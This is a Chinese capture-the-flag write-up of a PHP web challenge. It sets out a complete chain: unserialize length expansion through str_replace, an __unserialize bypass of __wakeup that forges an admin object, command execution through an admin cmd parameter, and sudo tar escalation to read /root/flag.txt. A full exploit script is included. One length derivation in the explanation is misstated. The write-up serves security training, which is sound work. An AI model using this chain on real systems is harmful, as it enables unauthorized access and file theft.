---
赛事: 第六届「长城杯」网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）
年份: 2026
阶段: 初赛
题目: configcenter
方向: Web（PHP 反序列化 · str_replace 长度膨胀 · sudo tar 提权）
来源:
  - 微信公众号「玄网安全」oPis《第六届"长城杯"网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）》2026-09-13
  - https://zone.ci/secarticles/wx/574791.html
  - https://github.com/CTF-Archives/CCB2026-Quals
抓取时间: 2026-12-13
完整度: 完整（原文未贴最终 flag，仅给出完整利用链与提权路径）
---

# configcenter

- 方向：Web
- 解出队伍数：1068
- 附件：无附加文件（题面 README 未挂附件，环境即题目）

## 题面

> 配置管理中心提供配置备份与恢复功能。审计发现有人在未登录状态下读取了管理员配置。
> 请复现该越权链路，并进一步读取服务器上的真实 flag。

## 入口：源码泄露

`/www.zip` 直接可下载，得到整站源码：`loader.php`、`config.php`、`admin.php`、`api/restore.php`、`class/User.php` 等。

## 加密/编码层

`loader.php` 的 `S()` 用 `SITE_KEY = bd18306e92864e39` 做三层变换：

```php
function S($s) {
    $s = base64_decode($s);
    $k = SITE_KEY;                    // bd18306e92864e39
    $out = '';
    for ($i = 0; $i < strlen($s); $i++) {
        $out .= chr(ord($s[$i]) ^ ord($k[$i % strlen($k)]));
    }
    // 再逐字符减去下标
    $res = '';
    for ($i = 0; $i < strlen($out); $i++) {
        $res .= chr((ord($out[$i]) - $i) & 0xFF);
    }
    return $res;
}
```

变形可逆，用于伪装配置文件内容，与主漏洞无直接关系，但读源码时必须先过这一层才能看到明文配置。

## 核心漏洞：`str_replace` 长度膨胀 + PHP 8 `__unserialize` 绕过 `__wakeup`

`api/restore.php` 逻辑（等价还原）：

```php
function safe_filter($s){
    return str_replace('x', 'xy', $s);      // 一个 'x' 变两个字符
}

$note = $_POST['note'];
$data = $_POST['data'];

$ser = 'a:2:{s:4:"note";s:'.strlen($note).':"'.$note.'";'
     . 's:4:"data";s:'.strlen($data).':"'.$data.'";}';

$obj = unserialize(safe_filter($ser));

if ($obj['data'] instanceof User && $obj['data']->role === 'admin') {
    $_SESSION['is_admin'] = true;
}
```

两个缺陷叠在一起：

1. `strlen()` 在 `str_replace` **之前**算，`unserialize()` 在 `str_replace` **之后**执行。只要 payload 里含 `x`，过滤后字符串变长，声明长度就会**短于**实际内容 —— 反序列化解析器读完声明长度的字符后不再跳过引号，直接把后面的字节当成数组结构解析。这就是经典的 PHP 反序列化长度膨胀。
2. `User` 类同时实现 `__wakeup()`（强制把 `role` 改成 `guest`）和 `__unserialize()`（原样写属性）。**PHP 8 中只要类定义了 `__unserialize`，`unserialize()` 就只走它、完全不走 `__wakeup`**。所以直接构造 `O:4:"User":1:{s:4:"role";s:5:"admin";}` 即可保住 `admin`。

## 构造 payload

注入段 `B`（故意不含 `x`，保证填充用的 `x` 全在可控前缀里）：

```
B = ';s:4:"data";O:4:"User":1:{s:4:"role";s:5:"admin";}}'
```

`note` 填 `k = 1 + len(B)` 个 `x`，再跟一个 `"` 和 `B`：

```python
B = ';s:4:"data";O:4:"User":1:{s:4:"role";s:5:"admin";}}'
note = ("x" * (1 + len(B))) + '"' + B
```

推导：过滤前 `strlen($note) = 1 + len(B)`；过滤后每个 `x` 变 `xy`，共 `2*(1+len(B))` 字符，`unserialize` 读走 `1+len(B)` 个字符后停在 `xyxy...` 中间，紧接着的 `"` 终结字符串、`;` 收尾，剩下的 `B` 被当成真正的数组元素解析。这样 `data` 键被我们注入的 `User` 对象顶替。

## 提权读真 flag

`config.php` / `admin.php` 里出现的 `flag{1f4c3f00-...}` 是**验收用假 flag**，判断通过后写在页面上的干扰项。真 flag 在 `/root/flag.txt`（root:root 600），`www-data` 直接读会 Permission denied。

`sudo -l` 显示：

```
(root) NOPASSWD: /usr/bin/tar
```

`tar` 的 `--to-command` / `-xOf` 都能读任意文件且以 root 身份运行。`admin.php` 提供一个 `cmd` 参数（管理员可用），于是：

```bash
sudo tar -cf /tmp/f.tar /root/flag.txt && tar -xOf /tmp/f.tar
```

## 完整利用脚本

```python
#!/usr/bin/env python3
import re
import requests

BASE = "http://TARGET"
s = requests.Session()

# ---- 阶段 1：越权成为 admin ----
B = ';s:4:"data";O:4:"User":1:{s:4:"role";s:5:"admin";}}'
note = ("x" * (1 + len(B))) + '"' + B

r = s.post(f"{BASE}/api/restore.php", data={"note": note, "data": "whatever"})
print("restore:", r.status_code, r.text[:200])

# ---- 阶段 2：管理员面板执行 sudo tar 读 /root/flag.txt ----
cmd = "sudo tar -cf /tmp/f.tar /root/flag.txt && tar -xOf /tmp/f.tar"
r = s.post(f"{BASE}/admin.php", data={"cmd": cmd})
print(r.text)

print(re.findall(r"flag\{[^}]+\}", r.text))
```

## Flag

原文（微信公众号「玄网安全」）**未贴出最终 flag 字符串**，仅给出上述完整链路与提权方式。按官方题解口径，执行上面脚本后 `/root/flag.txt` 内容即为 flag。本整理不臆造具体值。

## 要点回顾

- `strlen()` 与 `str_replace()` 的**执行顺序差**是长度膨胀的全部成因；只要"先量长度、后做替换"，就一定可打。
- PHP 8 的 `__unserialize` 优先级高于 `__wakeup`，是绕过 `__wakeup` 保护的标准手法；`__wakeup` 里的防御在 PHP 8 中等于不存在。
- 页面里能直接看到的 flag 要怀疑是验收假 flag；`sudo -l` 永远是拿 shell 后的第一件事。

## 参考

- 微信公众号「玄网安全」oPis《第六届"长城杯"网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）》2026-09-13，镜像 https://zone.ci/secarticles/wx/574791.html
- 原仓库 https://github.com/CTF-Archives/CCB2026-Quals
